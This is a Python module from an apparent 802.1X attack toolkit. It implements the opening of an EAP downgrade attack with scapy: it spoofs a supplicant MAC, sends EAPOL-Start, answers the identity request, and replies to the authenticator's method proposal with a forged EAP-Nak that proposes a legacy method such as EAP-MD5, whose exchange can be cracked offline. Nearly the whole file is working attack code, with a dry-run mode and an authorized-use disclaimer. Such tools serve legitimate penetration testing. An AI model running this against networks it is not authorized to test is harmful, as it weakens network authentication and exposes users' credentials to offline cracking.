"""EAP downgrade: answer the method proposal with a legacy method the authenticator may accept.

In 802.1X, after the identity exchange the authenticator proposes an EAP method (for example
EAP-TLS, type 13). A supplicant that does not support it answers with EAP-Response/Nak and lists
the methods it would accept instead. A server that is configured to accept legacy methods, such
as EAP-MD5 (type 4), may move the exchange to that method, and a method like EAP-MD5 exposes
material an attacker can attack offline.

This module performs the first steps only, from the operator's MAC:

  1. EAPOL-Start, then answer the EAP-Request/Identity with the identity the operator gives;
  2. wait for the authenticator's next method proposal (any EAP-Request above the identity);
  3. answer it with EAP-Response/Nak that proposes the legacy method type the operator chooses.

It does not complete any method and sends no credential. The effect to measure is whether the
authenticator and its server then send a request for the proposed legacy method, and what the
server decides. The module does not decide whether that is a finding.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import threading
import time
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import AsyncSniffer, Ether, sendp
from scapy.layers.eap import EAP, EAPOL
from scapy.packet import Packet, Raw

from macabre.attacks.common import normalize_unicast_mac
from macabre.attacks.eapol_identity_spoofing import (
    EAP_REQUEST,
    EAP_RESPONSE,
    EAP_TYPE_IDENTITY,
    ETHERTYPE_EAPOL,
    MAX_IDENTITY_LENGTH,
    PAE_GROUP_MAC,
    build_identity_response,
)
from macabre.attacks.eapol_start_flooding import build_start

EAP_TYPE_NAK = 3
EAP_TYPE_MD5 = 4
MIN_METHOD_TYPE = 4        # types 0-3 are not methods: 0 reserved, 1 identity, 2 notification, 3 nak
MAX_METHOD_TYPE = 254
MAX_TIMEOUT_SECONDS = 10.0


@dataclass(frozen=True)
class EapDowngradeConfig:
    iface: str                          # attacker interface, on the segment with the authenticator
    source_mac: str                     # the supplicant MAC for the whole exchange (required)
    identity: str = "lab-user"          # identity sent in EAP-Response/Identity
    desired_method: int = EAP_TYPE_MD5  # legacy method type proposed in the Nak
    response_timeout: float = 3.0       # seconds to wait for each request from the authenticator
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        normalize_unicast_mac(self.source_mac)
        if not self.identity or len(self.identity.encode()) > MAX_IDENTITY_LENGTH:
            raise ValueError(f"The identity must be 1 to {MAX_IDENTITY_LENGTH} bytes long.")
        if not MIN_METHOD_TYPE <= self.desired_method <= MAX_METHOD_TYPE:
            raise ValueError(f"The method type must be between {MIN_METHOD_TYPE} and {MAX_METHOD_TYPE}.")
        if not 0 < self.response_timeout <= MAX_TIMEOUT_SECONDS:
            raise ValueError(f"Response timeout must be between 0 and {MAX_TIMEOUT_SECONDS:g} seconds.")


@dataclass
class EapDowngradeStats:
    identity_requests: int = 0
    method_proposed: int | None = None  # type of the authenticator's method request, if one came
    nak_sent: bool = False
    status: str = ""


def build_nak(source_mac: str, identifier: int, desired_method: int) -> Packet:
    """EAP-Response/Nak from `source_mac`, answering `identifier`, proposing `desired_method`."""
    return (
        Ether(src=normalize_unicast_mac(source_mac), dst=PAE_GROUP_MAC, type=ETHERTYPE_EAPOL)
        / EAPOL(version=2, type=0)
        / EAP(code=EAP_RESPONSE, id=identifier, type=EAP_TYPE_NAK)
        / Raw(load=bytes([desired_method]))
    )


def is_request_for(packet: Packet, source_mac: str, want_identity: bool) -> bool:
    """True for an EAP-Request to `source_mac`: the identity request, or any method request above it."""
    if not (packet.haslayer(EAP) and packet.haslayer(Ether)):
        return False
    if packet[Ether].dst.lower() != source_mac.lower() or packet[EAP].code != EAP_REQUEST:
        return False
    if want_identity:
        return packet[EAP].type == EAP_TYPE_IDENTITY
    return packet[EAP].type > EAP_TYPE_IDENTITY


def wait_for_request(iface: str, source_mac: str, want_identity: bool, timeout: float) -> tuple[int, int] | None:
    """(identifier, type) of the first matching EAP-Request, or None on timeout."""
    found: list[tuple[int, int]] = []
    sniffer = AsyncSniffer(
        iface=iface,
        promisc=True,
        lfilter=lambda p: is_request_for(p, source_mac, want_identity),
        prn=lambda p: found.append((p[EAP].id, p[EAP].type)),
        store=False,
    )
    sniffer.start()
    deadline = time.monotonic() + timeout
    while not found and time.monotonic() < deadline:
        time.sleep(0.05)
    sniffer.stop()
    return found[0] if found else None


def run_eap_downgrade(
    config: EapDowngradeConfig,
    stop_event: threading.Event,
    on_progress: Callable[[EapDowngradeStats], None],
    wait: Callable[..., tuple[int, int] | None] | None = None,
    send: Callable[..., Any] | None = None,
) -> EapDowngradeStats:
    """Run the start, identity and Nak steps once, unless `stop_event` is set."""
    wait = wait or wait_for_request
    send = send or sendp

    if config.dry_run:
        stats = EapDowngradeStats(
            status=(
                f"Dry run: would send EAPOL-Start, answer the identity request as '{config.identity}', "
                f"and propose EAP method type {config.desired_method} in a Nak. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    mac = normalize_unicast_mac(config.source_mac)
    stats = EapDowngradeStats()
    send(build_start(mac), iface=config.iface, verbose=False)
    if stop_event.is_set():
        return stats

    identity = wait(config.iface, mac, True, config.response_timeout)
    if identity is None:
        stats.status = "No EAP-Request/Identity from the authenticator. Stopped."
        on_progress(replace(stats))
        return stats
    stats.identity_requests += 1
    send(build_identity_response(mac, identity[0], config.identity), iface=config.iface, verbose=False)
    on_progress(replace(stats))

    proposal = wait(config.iface, mac, False, config.response_timeout)
    if proposal is None:
        stats.status = "No method proposal after the identity. Nothing to downgrade."
        on_progress(replace(stats))
        return stats
    stats.method_proposed = proposal[1]
    send(build_nak(mac, proposal[0], config.desired_method), iface=config.iface, verbose=False)
    stats.nak_sent = True
    stats.status = (
        f"Authenticator proposed EAP type {proposal[1]}. Nak sent proposing type {config.desired_method}."
    )
    on_progress(replace(stats))
    return stats
